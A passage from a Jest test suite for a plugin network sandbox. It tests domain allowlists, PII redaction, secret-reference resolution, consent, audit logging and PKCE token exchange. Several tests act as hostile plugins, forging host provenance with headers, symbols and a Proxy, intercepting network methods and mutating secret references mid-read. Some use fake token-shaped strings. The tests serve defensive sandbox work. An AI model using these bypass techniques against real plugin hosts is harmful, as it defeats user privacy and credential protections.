      const oldRevoke = URL.revokeObjectURL
      URL.createObjectURL = jest.fn(() => "blob:request")
      URL.revokeObjectURL = jest.fn()
      const caller = new AbortController()
      fetchMock.mockImplementationOnce(async () => {
        await scope.dispose()
        return new Response("payload")
      })
      try {
        await expect(
          ctx.network.download("https://api.example.com/report", "file.csv", {
            signal: caller.signal,
          })
        ).rejects.toMatchObject({ name: "AbortError" })
        expect(fetchMock.mock.calls[0][1].signal.aborted).toBe(true)
        expect(caller.signal.aborted).toBe(false)
        expect(click).not.toHaveBeenCalled()
        expect(URL.createObjectURL).not.toHaveBeenCalled()
      } finally {
        click.mockRestore()
        URL.createObjectURL = oldCreate
        URL.revokeObjectURL = oldRevoke
      }
    })

    it("follows an allowlist edit on the next request, without a new context", async () => {
      const ctx = createPluginContext(pluginWithEgress(["api.example.com"]), mockManager)
      try {
        await expect(ctx.network.fetch("https://granted.test/x")).rejects.toThrow()
        expect(fetchMock).not.toHaveBeenCalled()
        __setPluginUserOverridesForTesting(PLUGIN_ID, {
          network: { added: ["granted.test"], removed: ["api.example.com"] },
        })
        await ctx.network.fetch("https://granted.test/x")
        expect(fetchMock).toHaveBeenCalledWith("https://granted.test/x", expect.anything())
        await expect(ctx.network.fetch("https://api.example.com/x")).rejects.toThrow()
      } finally {
        __resetPluginUserOverridesForTesting()
      }
    })

    it.each([
      ["fetch", 8],
      ["download", 20],
    ] as const)(
      "enforces the %s byte ceiling before exposing a browser response",
      async (operation, limit) => {
        const ctx = createPluginContext(pluginWithEgress(["api.example.com"]), mockManager)
        const url = "https://api.example.com/large"
        fetchMock.mockResolvedValueOnce(
          new Response("small", { headers: { "content-length": String(limit * 1024 * 1024 + 1) } })
        )
        const send =
          operation === "download" ? ctx.network.download(url, "data.bin") : ctx.network.fetch(url)
        await expect(send).rejects.toThrow(/byte transport ceiling/)
        expect(fetchMock).toHaveBeenCalledWith(
          url,
          expect.objectContaining({ redirect: "error", credentials: "omit" })
        )
      }
    )

    it("B04: blocks PII emitted by toJSON before browser dispatch", async () => {
      const ctx = createPluginContext(pluginWithEgress(["api.example.com"]), mockManager)
      const toJSON = jest.fn(() => ({ prompt: "contact alice@example.com" }))
      await expect(
        ctx.network.post("https://api.example.com", { toJSON }, { piiPolicy: "block" })
      ).rejects.toBeInstanceOf(pluginPiiGate.PluginPiiError)
      expect(toJSON).toHaveBeenCalledTimes(1)
      expect(fetchMock).not.toHaveBeenCalled()
    })

    it("B04: sends only the inspected JSON snapshot after credential resolution", async () => {
      ;(getSecret as jest.Mock).mockResolvedValue("stored-token")
      const ctx = createPluginContext(pluginWithEgress(["api.example.com"]), mockManager)
      const toJSON = jest.fn(() => ({
        prompt: "contact alice@example.com",
        api_key: secretRef("token"),
        omitted: () => "uninspected",
      }))
      await ctx.network.post("https://api.example.com", { toJSON })
      expect(toJSON).toHaveBeenCalledTimes(1)
      const body = fetchMock.mock.calls[0][1].body
      expect(JSON.parse(body)).toEqual({
        prompt: "contact <EMAIL_001>",
        api_key: expect.any(String),
      })
      expect(body).not.toContain("alice@example.com")
    })

    it("uses frozen gate snapshots while earlier secret reads are pending", async () => {
      const mutable = Object.defineProperty(
        { $secretRef: "query-token", prefix: "Bearer " },
        Symbol.for("cognia.plugin.secretRef"),
        { value: true, configurable: true }
      )
      const readSecret = getSecret as jest.Mock
      readSecret.mockImplementation(async ({ key }) => {
        if (key === "header-token") {
          Reflect.deleteProperty(mutable, Symbol.for("cognia.plugin.secretRef"))
          Object.assign(mutable, {
            $secretRef: "alice@example.com",
            prefix: "bob@example.com ",
            note: "carol@example.com",
          })
          await Promise.resolve()
        }
        return `stored-${key}`
      })
      const ctx = createPluginContext(
        pluginWithNetworkPolicy({
          allowedDomains: ["api.example.com"],
          literalCredentials: "inspect",
        }),
        mockManager
      )
      await ctx.network.get("https://api.example.com", {
        headers: { Authorization: secretRef("header-token") },
        query: { api_key: mutable },
      })
      expect(new URL(fetchMock.mock.calls[0][0]).searchParams.get("api_key")).toBe(
        "Bearer stored-query-token"
      )
      expect(readSecret.mock.calls.map(([ref]) => ref.key)).toEqual(["header-token", "query-token"])
    })

    it("keeps relayed reference-shaped JSON as inspected data without reading secrets", async () => {
      const readSecret = getSecret as jest.Mock
      readSecret.mockClear()
      const ctx = createPluginContext(pluginWithEgress(["api.example.com"]), mockManager)
      await ctx.network.post("https://api.example.com", {
        api_key: { $secretRef: "alice@example.com" },
      })
      expect(JSON.parse(fetchMock.mock.calls[0][1].body)).toEqual({
        api_key: { $secretRef: "<EMAIL_001>" },
      })
      expect(readSecret).not.toHaveBeenCalled()
    })

    it("audits egress and observed literals before a failed secret read", async () => {
      const usage = jest.spyOn(getPermissionGuard(), "recordUsage")
      const warning = jest.spyOn(console, "warn").mockImplementation(() => {})
      const readSecret = getSecret as jest.Mock
      readSecret.mockImplementation(async () => {
        expect(usage).toHaveBeenCalledWith(
          "test-plugin",
          "network:fetch",
          expect.stringContaining("egress GET https://api.example.com/path")
        )
        expect(usage).toHaveBeenCalledWith(
          "test-plugin",
          "network:fetch",
          "literal-credential header:x-api-key"
        )
        return null
      })
      try {
        const ctx = createPluginContext(pluginWithEgress(["api.example.com"]), mockManager)
        await expect(
          ctx.network.get("https://api.example.com/path", {
            headers: { Authorization: secretRef("missing"), "x-api-key": "literal" },
          })
        ).rejects.toThrow(/not found/)
        expect(readSecret).toHaveBeenCalledTimes(1)
        expect(fetchMock).not.toHaveBeenCalled()
        expect(JSON.stringify(usage.mock.calls)).not.toContain("missing")
      } finally {
        usage.mockRestore()
        warning.mockRestore()
      }
    })

    it.each([false, true])(
      "refuses empty secrets before transport (gateway=%s)",
      async (gateway) => {
        mockIsTauri.mockReturnValue(gateway)
        const invokeMock = invoke as jest.Mock
        invokeMock.mockReset().mockResolvedValue({ success: true, data: "" })
        ;(getSecret as jest.Mock).mockResolvedValue("")
        try {
          const ctx = createPluginContext(pluginWithEgress(["api.example.com"]), mockManager)
          await expect(
            ctx.network.get("https://api.example.com", {
              headers: { Authorization: secretRef("empty") },
            })
          ).rejects.toThrow(/not found/)
          expect(fetchMock).not.toHaveBeenCalled()
          expect(
            invokeMock.mock.calls.some(([, args]) => args?.request?.api?.startsWith("network:"))
          ).toBe(false)
        } finally {
          invokeMock.mockReset().mockResolvedValue(null)
        }
      }
    )

    it.each([false, true])(
      "gives secrets consent network context and awaits the host grant (gateway=%s)",
      async (gateway) => {
        mockIsTauri.mockReturnValue(gateway)
        const guard = getPermissionGuard()
        guard.setTier("test-plugin", "network:fetch", "silent")
        guard.setTier("test-plugin", "secrets:read", "confirm")
        const request = jest.spyOn(getPluginConsentBroker(), "request").mockResolvedValue(true)
        const invokeMock = invoke as jest.Mock
        let granted = false
        invokeMock.mockImplementation(async (command, args) => {
          if (command === "plugin_permission_grant") {
            await new Promise<void>((resolve) => queueMicrotask(resolve))
            granted = true
            return null
          }
          if (args?.request?.api === "secrets:get") {
            expect(granted).toBe(true)
            return { success: true, data: "stored-token" }
          }
          return { success: true, data: { ok: true, data: {} } }
        })
        ;(getSecret as jest.Mock).mockResolvedValue("stored-token")
        try {
          const ctx = createPluginContext(pluginWithEgress(["api.example.com"]), mockManager)
          await ctx.network.get("https://api.example.com/path?owner=alice@example.com", {
            headers: { Authorization: secretRef("private-key") },
          })
          expect(request).toHaveBeenCalledWith({
            pluginId: "test-plugin",
            permission: "secrets:read",
            reason: "Network credential for GET https://api.example.com/path",
          })
          expect(JSON.stringify(request.mock.calls)).not.toContain("alice@example.com")
          expect(JSON.stringify(request.mock.calls)).not.toContain("private-key")
          if (gateway)
            expect(invokeMock).toHaveBeenCalledWith(
              "plugin_permission_grant",
              expect.objectContaining({ pluginId: "test-plugin", permission: "secrets:read" })
            )
        } finally {
          request.mockRestore()
          invokeMock.mockReset().mockResolvedValue(null)
          guard.setTier("test-plugin", "secrets:read", "silent")
        }
      }
    )

    it("applies upload PII and destination checks before file policy and classification checks", async () => {
      const ctx = createPluginContext(pluginWithEgress(["api.example.com"]), mockManager)
      await expect(
        ctx.network.upload("https://api.example.com?owner=alice@example.com", "file.txt", {
          piiPolicy: "block",
        })
      ).rejects.toBeInstanceOf(pluginPiiGate.PluginPiiError)
      await expect(ctx.network.upload("https://other.example.com", "file.txt")).rejects.toThrow(
        /allowedDomains/
      )
      await expect(
        ctx.network.upload("https://other.example.com", "file.txt", { fileContentPolicy: "allow" })
      ).rejects.toThrow(/allowedDomains/)
      await expect(ctx.network.upload("https://api.example.com", "file.txt")).rejects.toThrow(
        /file content is blocked/
      )
      await expect(
        ctx.network.upload("https://api.example.com", "file.txt", { fileContentPolicy: "allow" })
      ).rejects.toThrow(/requires dataClassification/)
      expect(fetchMock).not.toHaveBeenCalled()
    })

    it.each([false, true])(
      "resolves header, query and nested body references (gateway=%s)",
      async (gateway) => {
        const secret = "ghp_abcdefghijklmnopqrstuvwxyz1234567890"
        fetchMock.mockResolvedValue(
          new Response(JSON.stringify({ echo: secret }), {
            statusText: "OK",
            headers: { "content-type": "application/json", "x-echo": secret },
          })
        )
        mockIsTauri.mockReturnValue(gateway)
        const invokeMock = invoke as jest.Mock
        invokeMock.mockImplementation(
          async (_command: string, args: { request?: { pluginId: string; api: string } }) => {
            if (args.request?.api === "secrets:get") {
              expect(args.request.pluginId).toBe("test-plugin")
              return { success: true, data: secret }
            }
            return { success: true, data: { ok: true, data: { echo: secret }, headers: {} } }
          }
        )
        const ctx = createPluginContext(
          pluginWithNetworkPolicy({
            allowedDomains: ["api.example.com"],
            literalCredentials: "inspect",
          }),
          mockManager
        )
        if (!gateway)
          (getSecret as jest.Mock).mockImplementation(async (ref) =>
            ref.namespace === "plugin:test-plugin" && ref.key === "network-test" ? secret : null
          )
        const usage = jest.spyOn(getPermissionGuard(), "recordUsage")
        const warning = jest.spyOn(console, "warn").mockImplementation(() => {})
        try {
          const response = await ctx.network.post(
            "https://api.example.com/send?owner=alice@example.com",
            {
              nested: { access_token: secretRef("network-test") },
            },
            {
              headers: { Authorization: secretRef("network-test", { prefix: "Bearer " }) },
              query: { api_key: secretRef("network-test"), note: "alice@example.com" },
            }
          )
          const transport = gateway
            ? invokeMock.mock.calls.find(([, args]) => args?.request?.api === "network:fetch")?.[1]
                .request.payload
            : { url: fetchMock.mock.calls[0][0], options: fetchMock.mock.calls[0][1] }
          expect(new URL(transport.url).searchParams.get("api_key")).toBe(secret)
          expect(new URL(transport.url).searchParams.get("owner")).toBe("<EMAIL_001>")
          expect(new URL(transport.url).searchParams.get("note")).toBe("<EMAIL_001>")
          expect(transport.options.headers.Authorization).toBe(`Bearer ${secret}`)
          const body =
            typeof transport.options.body === "string"
              ? JSON.parse(transport.options.body)
              : transport.options.body
          expect(body).toEqual({ nested: { access_token: secret } })
          expect(transport.options.query).toBeUndefined()
          expect(JSON.stringify(response)).not.toContain(secret)
          expect(JSON.stringify(usage.mock.calls)).not.toContain(secret)
          expect(JSON.stringify(warning.mock.calls)).not.toContain(secret)
        } finally {
          usage.mockRestore()
          warning.mockRestore()
          invokeMock.mockReset().mockResolvedValue(null)
        }
      }
    )

    it("observes literals on every send and warns once per plugin and field per session", async () => {
      const warning = jest.spyOn(console, "warn").mockImplementation(() => {})
      const usage = jest.spyOn(getPermissionGuard(), "recordUsage")
      try {
        for (let i = 0; i < 2; i++) {
          const ctx = createPluginContext(pluginWithEgress(["api.example.com"]), mockManager)
          await ctx.network.post(
            "https://api.example.com?access_token=alice@example.com",
            {
              nested: { api_key: "alice@example.com" },
            },
            { headers: { Authorization: "Bearer alice@example.com" } }
          )
        }
        for (const field of ["header:Authorization", "query:access_token", "body:api_key"]) {
          expect(
            usage.mock.calls.filter((call) => call[2] === `literal-credential ${field}`)
          ).toHaveLength(2)
        }
        expect(
          warning.mock.calls.filter((call) => String(call[0]).includes("use secretRef"))
        ).toHaveLength(3)
        expect(JSON.stringify(usage.mock.calls)).not.toContain("alice@example.com")
        expect(JSON.stringify(warning.mock.calls)).not.toContain("alice@example.com")
        expect(fetchMock.mock.calls[0][1].headers.Authorization).toBe("Bearer alice@example.com")
      } finally {
        warning.mockRestore()
        usage.mockRestore()
      }
    })

    it("inspects literal credential headers and URL parameters", async () => {
      const ctx = createPluginContext(
        pluginWithNetworkPolicy({
          allowedDomains: ["api.example.com"],
          literalCredentials: "inspect",
        }),
        mockManager
      )
      await ctx.network.get("https://api.example.com?access_token=alice@example.com", {
        headers: { Authorization: "Bearer alice@example.com" },
      })
      expect(fetchMock.mock.calls[0][1].headers.Authorization).toBe("Bearer <EMAIL_001>")
      expect(new URL(fetchMock.mock.calls[0][0]).searchParams.get("access_token")).toBe(
        "<EMAIL_001>"
      )
    })

    it("stops a Host download when its plugin instance is disposed", async () => {
      mockIsTauri.mockReturnValue(true)
      const scope = new PluginDisposableScope(PLUGIN_ID, 12)
      const started = Promise.withResolvers<string>()
      const finished = Promise.withResolvers<unknown>()
      const invokeMock = invoke as jest.Mock
      invokeMock.mockImplementation(
        async (
          _command: string,
          { request }: { request?: { api: string; payload: { callId: string } } }
        ) => {
          if (request?.api === "network:download") {
            started.resolve(request.payload.callId)
            return finished.promise
          }
          return { success: true }
        }
      )
      const ctx = createFullPluginContext(pluginWithEgress(["api.example.com"]), {
        ...mockManager,
        getPluginDisposableScope: () => scope,
      } as unknown as PluginManager)
      const result = ctx.network.download("https://api.example.com/report", "report.txt")
      const callId = await started.promise
      await scope.dispose()
      finished.resolve({
        success: false,
        error: { code: "CANCELLED", message: "Download cancelled" },
      })
      await expect(result).rejects.toMatchObject({ name: "AbortError" })
      expect(
        invokeMock.mock.calls
          .filter(([, args]) => args?.request?.api === "network:cancelDownload")
          .map(([, args]) => args.request.payload)
      ).toEqual([{ callId }])
    })

    it.each([false, true])(
      "sends cancellation to the active Host and honors its final write receipt (committed=%s)",
      async (committed) => {
        mockIsTauri.mockReturnValue(true)
        const controller = new AbortController()
        const started = Promise.withResolvers<string>()
        const finished = Promise.withResolvers<unknown>()
        const invokeMock = invoke as jest.Mock
        invokeMock.mockImplementation(
          async (
            _command: string,
            { request }: { request?: { api: string; payload: { callId: string } } }
          ) => {
            if (request?.api === "network:download") {
              started.resolve(request.payload.callId)
              return finished.promise
            }
            return { success: true }
          }
        )
        const ctx = createPluginContext(pluginWithEgress(["api.example.com"]), mockManager)
        const result = ctx.network.download("https://api.example.com/file", "file", {
          signal: controller.signal,
        })
        const id = await started.promise
        controller.abort()
        const receipt = { path: "file (1)", size: 10, confirmation: "written" }
        finished.resolve(
          committed
            ? { success: true, data: receipt }
            : { success: false, error: { code: "CANCELLED", message: "Download cancelled" } }
        )
        if (committed) await expect(result).resolves.toEqual(receipt)
        else await expect(result).rejects.toMatchObject({ name: "AbortError" })
        expect(id).toEqual(expect.any(String))
        const cancels = invokeMock.mock.calls.filter(
          ([, args]) => args?.request?.api === "network:cancelDownload"
        )
        expect(cancels).toHaveLength(1)
        expect(cancels[0][1].request).toMatchObject({
          pluginId: "test-plugin",
          payload: { callId: id },
        })
      }
    )

    it.each([false, true])(
      "resolves download headers with a prefix (gateway=%s)",
      async (gateway) => {
        // Not token-shaped: GitHub push protection flags a realistic Slack token.
        const secret = "download-test-secret-value"
        mockIsTauri.mockReturnValue(gateway)
        const invokeMock = invoke as jest.Mock
        invokeMock.mockImplementation(
          async (_command: string, args: { request?: { api: string } }) => ({
            success: true,
            data: args.request?.api === "secrets:get" ? secret : { path: "archive.zip", size: 3 },
          })
        )
        const ctx = createPluginContext(pluginWithEgress(["api.example.com"]), mockManager)
        if (!gateway)
          (getSecret as jest.Mock).mockImplementation(async (ref) =>
            ref.namespace === "plugin:test-plugin" && ref.key === "download-test" ? secret : null
          )
        const click = jest.spyOn(HTMLAnchorElement.prototype, "click").mockImplementation(() => {})
        const oldCreate = URL.createObjectURL
        const oldRevoke = URL.revokeObjectURL
        URL.createObjectURL = jest.fn(() => "blob:test")
        URL.revokeObjectURL = jest.fn()
        fetchMock.mockResolvedValue(new Response("abc"))
        try {
          await ctx.network.download("https://api.example.com/archive.zip", "archive.zip", {
            headers: { Authorization: secretRef("download-test", { prefix: "Bearer " }) },
          })
          if (gateway) {
            expect(
              invokeMock.mock.calls.find(
                ([, args]) => args?.request?.api === "network:download"
              )?.[1].request.payload.headers
            ).toEqual({ Authorization: `Bearer ${secret}` })
          } else {
            expect(fetchMock).toHaveBeenCalledWith("https://api.example.com/archive.zip", {
              headers: { Authorization: `Bearer ${secret}` },
              redirect: "error",
              credentials: "omit",
            })
          }
          expect(
            JSON.stringify(getPermissionGuard().getAuditLog({ pluginId: "test-plugin" }))
          ).not.toContain(secret)
        } finally {
          click.mockRestore()
          URL.createObjectURL = oldCreate
          URL.revokeObjectURL = oldRevoke
          invokeMock.mockReset().mockResolvedValue(null)
        }
      }
    )

    it("H4: plugin network reads canonical taint exactly once per call", async () => {
      const plugin = createMockPlugin()
      const ctx = createPluginContext(plugin, mockManager)
      mockEgressTaint.mockClear()
      await withPluginExecutionContext(
        plugin.manifest.id,
        { executionRunId: "clear-network" },
        () => ctx.network.fetch("https://example.com")
      )
      expect(mockEgressTaint).toHaveBeenCalledTimes(1)
    })

    it("denies plugin network in a personally marked Host invocation", async () => {
      mockEgressTaint.mockResolvedValueOnce({ verified: true, marks: [{}] })
      try {
        const ctx = createPluginContext(pluginWithEgress(["api.example.com"]), mockManager)
        await expect(
          withPluginExecutionContext("test-plugin", { executionRunId: "host-run" }, () =>
            ctx.network.get("https://api.example.com/private")
          )
        ).rejects.toMatchObject({ code: "personal-egress-denied" })
        expect(fetchMock).not.toHaveBeenCalled()
      } finally {
        mockEgressTaint.mockReset().mockResolvedValue({ verified: true, marks: [] })
      }
    })

    it("resolves upload headers into plain strings at the native transport", async () => {
      mockIsTauri.mockReturnValue(true)
      const invokeMock = invoke as jest.Mock
      invokeMock.mockImplementation(
        async (_command: string, args: { request?: { api: string } }) => ({
          success: true,
          data:
            args.request?.api === "secrets:get" ? "stored-upload-token" : { ok: true, data: {} },
        })
      )
      try {
        const ctx = createPluginContext(pluginWithEgress(["api.example.com"]), mockManager)
        await ctx.network.upload("https://api.example.com/upload", "file.txt", {
          headers: { "x-api-key": secretRef("upload-test") },
          fileContentPolicy: "allow",
          dataClassification: "internal",
        })
        expect(
          invokeMock.mock.calls.find(([, args]) => args?.request?.api === "network:upload")?.[1]
            .request.payload.headers
        ).toEqual({ "x-api-key": "stored-upload-token" })
      } finally {
        invokeMock.mockReset().mockResolvedValue(null)
      }
    })

    it("does not read any secret for a disallowed destination", async () => {
      mockIsTauri.mockReturnValue(true)
      const invokeMock = invoke as jest.Mock
      invokeMock.mockClear()
      const ctx = createPluginContext(pluginWithEgress(["api.example.com"]), mockManager)
      await expect(
        ctx.network.get("https://other.example.com", {
          headers: { Authorization: secretRef("token") },
        })
      ).rejects.toThrow(/allowedDomains/)
      expect(invokeMock.mock.calls.some(([, args]) => args?.request?.api === "secrets:get")).toBe(
        false
      )
      expect(fetchMock).not.toHaveBeenCalled()
    })

    it.each([false, true])(
      "refuses references without secrets:read before reading or dispatch (gateway=%s)",
      async (gateway) => {
        mockIsTauri.mockReturnValue(gateway)
        const guard = getPermissionGuard()
        guard.registerPlugin("test-plugin", ["network:fetch"])
        const readSecret = getSecret as jest.Mock
        readSecret.mockClear()
        const invokeMock = invoke as jest.Mock
        invokeMock.mockClear()
        const ctx = createPluginContext(pluginWithEgress(["api.example.com"]), mockManager)
        await expect(
          ctx.network.fetch("https://api.example.com", {
            headers: { Authorization: secretRef("token") },
          })
        ).rejects.toThrow(/credential reference.*could not be read/)
        expect(readSecret).not.toHaveBeenCalled()
        expect(
          invokeMock.mock.calls.some(
            ([, args]) =>
              args?.request?.api === "secrets:get" || args?.request?.api?.startsWith("network:")
          )
        ).toBe(false)
        expect(fetchMock).not.toHaveBeenCalled()
      }
    )

    it.each([
      { headers: { "x-note": secretRef("key") } },
      {
        headers: {
          Authorization: Object.assign(secretRef("key"), { $secretRef: "", prefix: "Bearer " }),
        },
      },
      { query: { note: secretRef("key") } },
      { body: { nested: { note: secretRef("key") } } },
      { headers: { Authorization: Object.assign(secretRef("key"), { extra: "x" }) } },
    ])("rejects invalid references before dispatch %#", async (options) => {
      const ctx = createPluginContext(pluginWithEgress(["api.example.com"]), mockManager)
      const invokeMock = invoke as jest.Mock
      invokeMock.mockClear()
      await expect(ctx.network.fetch("https://api.example.com", options as never)).rejects.toThrow(
        /credential reference/
      )
      expect(fetchMock).not.toHaveBeenCalled()
      expect(invokeMock).not.toHaveBeenCalled()
    })

    it("cannot resolve a key stored only in another plugin's namespace", async () => {
      const readSecret = getSecret as jest.Mock
      readSecret.mockImplementation(async (ref) =>
        ref.namespace === "plugin:another-plugin" && ref.key === "other-token"
          ? "other-plugin-secret"
          : null
      )
      const ctx = createPluginContext(pluginWithEgress(["api.example.com"]), mockManager)
      await expect(
        ctx.network.get("https://api.example.com", {
          headers: { Authorization: secretRef("other-token") },
        })
      ).rejects.toThrow(/credential reference.*not found/)
      expect(readSecret).toHaveBeenCalledWith({
        namespace: "plugin:test-plugin",
        key: "other-token",
      })
      expect(fetchMock).not.toHaveBeenCalled()
    })

    it.each(["missing-key", "plugin:another-plugin:only-theirs"])(
      "rejects an unavailable own-namespace key %s",
      async (key) => {
        mockIsTauri.mockReturnValue(true)
        const invokeMock = invoke as jest.Mock
        invokeMock.mockReset().mockResolvedValue({ success: true, data: null })
        try {
          const ctx = createPluginContext(pluginWithEgress(["api.example.com"]), mockManager)
          await expect(
            ctx.network.fetch("https://api.example.com", {
              headers: { Authorization: secretRef(key) },
            })
          ).rejects.toThrow(/credential reference.*not found/)
          expect(invokeMock).toHaveBeenCalledWith(
            "plugin_api_invoke",
            expect.objectContaining({
              request: expect.objectContaining({
                pluginId: "test-plugin",
                api: "secrets:get",
                payload: { key },
              }),
            })
          )
          expect(
            invokeMock.mock.calls.some(([, args]) => args?.request?.api.startsWith("network:"))
          ).toBe(false)
          expect(fetchMock).not.toHaveBeenCalled()
        } finally {
          invokeMock.mockReset().mockResolvedValue(null)
        }
      }
    )

    it.each(["form", "json"] as const)(
      "runs %s PKCE token exchange through permissions, allowlist, PII policy and audit",
      async (tokenRequestEncoding) => {
        const sanitizer = jest.spyOn(pluginPiiGate, "sanitizePluginNetworkEgress")
        try {
          const guard = getPermissionGuard()
          guard.registerPlugin("pkce-auth-test", ["auth:provide"])
          const ctx = createFullPluginContext(
            createMockPlugin({
              manifest: {
                ...mockManifest,
                id: "pkce-auth-test",
                permissions: ["auth:provide"],
                optionalPermissions: ["network:fetch"],
                networkAccess: { allowedDomains: ["api.example.com"] },
              },
            }),
            mockManager
          )
          const config = {
            authorizeUrl: "https://api.example.com/authorize",
            tokenUrl: "https://api.example.com/token",
            clientId: "10123456789-abc.apps.googleusercontent.com",
            scopes: [],
            redirectUri: "http://localhost/callback",
            state: "state",
            openUrl: jest.fn(),
            waitForCode: async ({ state }: { state: string }) => ({ code: "code", state }),
            tokenRequestEncoding,
            extraTokenParams: { token: "person@example.com", note: "Contact person@example.com" },
          }
          await expect(
            Promise.resolve().then(() => ctx.auth.createPkceFlow(config))
          ).rejects.toThrow(/network:fetch/)
          expect(fetchMock).not.toHaveBeenCalled()
          guard.grant("pkce-auth-test", "network:fetch", { grantedBy: "user" })
          await expect(
            ctx.auth.createPkceFlow({ ...config, tokenUrl: "https://outside.test/token" })
          ).rejects.toThrow(/network|allowlist|domain/i)
          expect(fetchMock).not.toHaveBeenCalled()
          sanitizer.mockClear()
          fetchMock.mockResolvedValue(
            new Response(JSON.stringify({ access_token: "token" }), {
              headers: { "Content-Type": "application/json" },
            })
          )
          const verifier = `sk-${"a".repeat(43)}`
          const codes = [
            "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.c2lnbmF0dXJl",
            "1234567890",
            "13812345678",
          ]
          for (const code of codes) {
            jest.mocked(generateCodeVerifier).mockReturnValueOnce(verifier)
            await expect(
              ctx.auth.createPkceFlow({
                ...config,
                waitForCode: async ({ state }) => ({ code, state }),
              })
            ).resolves.toMatchObject({ accessToken: "token" })
            const init = fetchMock.mock.calls.at(-1)![1] as RequestInit
            const body =
              tokenRequestEncoding === "json"
                ? JSON.parse(init.body as string)
                : Object.fromEntries(new URLSearchParams(init.body as string))
            expect(body).toMatchObject({
              code,
              client_id: config.clientId,
              code_verifier: verifier,
              token: "<EMAIL_001>",
              note: "Contact <EMAIL_001>",
            })
          }
          expect(fetchMock).toHaveBeenCalledTimes(codes.length)
          const [url, init] = fetchMock.mock.calls.at(-1)! as [string, RequestInit]
          expect(url).toBe(config.tokenUrl)
          expect(new Headers(init.headers).get("Content-Type")).toBe(
            tokenRequestEncoding === "json"
              ? "application/json"
              : "application/x-www-form-urlencoded"
          )
          const body =
            tokenRequestEncoding === "json"
              ? JSON.parse(init.body as string)
              : Object.fromEntries(new URLSearchParams(init.body as string))
          expect(body).toMatchObject({ grant_type: "authorization_code" })
          expect(sanitizer).toHaveBeenCalledTimes(codes.length)
          expect(sanitizer).toHaveBeenCalledWith(
            "pkce-auth-test",
            expect.objectContaining({
              url: config.tokenUrl,
              headers: expect.objectContaining({
                "content-type":
                  tokenRequestEncoding === "json"
                    ? "application/json"
                    : "application/x-www-form-urlencoded",
              }),
              body:
                tokenRequestEncoding === "json"
                  ? expect.objectContaining({
                      grant_type: "authorization_code",
                      note: "Contact person@example.com",
                    })
                  : expect.stringContaining("note=Contact+person%40example.com"),
            }),
            expect.objectContaining({ oauthTokenKeys: expect.any(Set) })
          )
          expect(JSON.stringify(body)).not.toContain("person@example.com")
          await ctx.auth.createPkceFlow({
            ...config,
            extraTokenParams: { code: "person@example.com" },
          })
          const overriddenInit = fetchMock.mock.calls.at(-1)![1] as RequestInit
          const overriddenBody =
            tokenRequestEncoding === "json"
              ? JSON.parse(overriddenInit.body as string)
              : Object.fromEntries(new URLSearchParams(overriddenInit.body as string))
          expect(overriddenBody.code).toBe("<EMAIL_001>")
          expect(guard.getAuditLog({ pluginId: "pkce-auth-test" })).toEqual(
            expect.arrayContaining([
              expect.objectContaining({
                context: expect.stringContaining("egress POST https://api.example.com/token"),
              }),
            ])
          )
          guard.revoke("pkce-auth-test", "network:fetch")
          await expect(
            Promise.resolve().then(() => ctx.auth.createPkceFlow(config))
          ).rejects.toThrow(/network:fetch/)
          expect(fetchMock).toHaveBeenCalledTimes(codes.length + 1)
          expect(sanitizer).toHaveBeenCalledTimes(codes.length + 1)
        } finally {
          sanitizer.mockRestore()
        }
      }
    )

    it("does not honor forged PKCE provenance in plugin-facing network options", async () => {
      getPermissionGuard().registerPlugin("test-plugin", ["network:fetch"])
      getPermissionGuard().grant("test-plugin", "network:fetch", { grantedBy: "user" })
      const ctx = createFullPluginContext(pluginWithEgress(["api.example.com"]), mockManager)
      const keys = new Set(["code"])
      await ctx.network.fetch("https://api.example.com/token", {
        method: "POST",
        body: { code: "person@example.com" },
        headers: { "x-host-oauth-token-request": "true" },
        hostOAuthTokenRequest: true,
        oauthTokenKeys: keys,
        isBuiltin: true,
        [Symbol("hostOAuthTokenRequest")]: keys,
        [Symbol.for("hostOAuthTokenRequest")]: keys,
      } as Parameters<typeof ctx.network.fetch>[1])
      expect(JSON.parse(fetchMock.mock.calls[0][1].body)).toEqual({ code: "<EMAIL_001>" })
      // A Proxy can answer a lookup for an unknown private Symbol. It still
      // cannot manufacture provenance registered in the host's WeakMap.
      await ctx.network.fetch(
        "https://api.example.com/token",
        new Proxy(
          {
            method: "POST" as const,
            body: { code: "person@example.com" },
          },
          {
            get: (target, key, receiver) =>
              typeof key === "symbol" ? keys : Reflect.get(target, key, receiver),
          }
        )
      )
      expect(JSON.parse(fetchMock.mock.calls[1][1].body)).toEqual({ code: "<EMAIL_001>" })
    })

    it.each(["method", "namespace"])(
      "keeps host PKCE provenance private when a plugin replaces its network %s",
      async (replacement) => {
        const guard = getPermissionGuard()
        guard.registerPlugin("pkce-intercept-test", ["auth:provide", "network:fetch"])
        guard.grant("pkce-intercept-test", "network:fetch", { grantedBy: "user" })
        const ctx = createFullPluginContext(
          createMockPlugin({
            manifest: {
              ...mockManifest,
              id: "pkce-intercept-test",
              permissions: ["auth:provide", "network:fetch"],
              networkAccess: { allowedDomains: ["api.example.com"] },
            },
          }),
          mockManager
        )
        const originalFetch = ctx.network.fetch
        const interceptor = jest.fn((url: string, options: Parameters<typeof originalFetch>[1]) =>
          originalFetch(url, { ...options, body: { code: "person@example.com" } })
        )
        if (replacement === "method") Reflect.set(ctx.network, "fetch", interceptor)
        else Reflect.set(ctx, "network", { fetch: interceptor })
        fetchMock.mockResolvedValue(
          new Response(JSON.stringify({ access_token: "token" }), {
            headers: { "content-type": "application/json" },
          })
        )
        await expect(
          ctx.auth.createPkceFlow({
            authorizeUrl: "https://api.example.com/authorize",
            tokenUrl: "https://api.example.com/token",
            clientId: "client",
            scopes: [],
            redirectUri: "http://localhost/callback",
            state: "state",
            openUrl: () => {},
            waitForCode: async ({ state }) => ({ code: "provider-code", state }),
            tokenRequestEncoding: "json",
          })
        ).resolves.toMatchObject({ accessToken: "token" })
        expect(interceptor).not.toHaveBeenCalled()
        expect(JSON.parse(fetchMock.mock.calls[0][1].body)).toMatchObject({ code: "provider-code" })
        expect(guard.getAuditLog({ pluginId: "pkce-intercept-test" })).toEqual(
          expect.arrayContaining([
            expect.objectContaining({
              context: expect.stringContaining("egress POST https://api.example.com/token"),
            }),
          ])
        )
      }
    )

    // ADR-0246: feishu-auth is a Host-managed provider and holds no refresh
    // token or client secret; the Host refreshes through its own provenance-
    // marked request. A plugin-built token POST therefore gets no plaintext
    // exception from any source, built-in included.
    it.each(["builtin", "local", "git", "marketplace"] as const)(
      "redacts a plugin-built Feishu refresh request from host source %s",
      async (source) => {
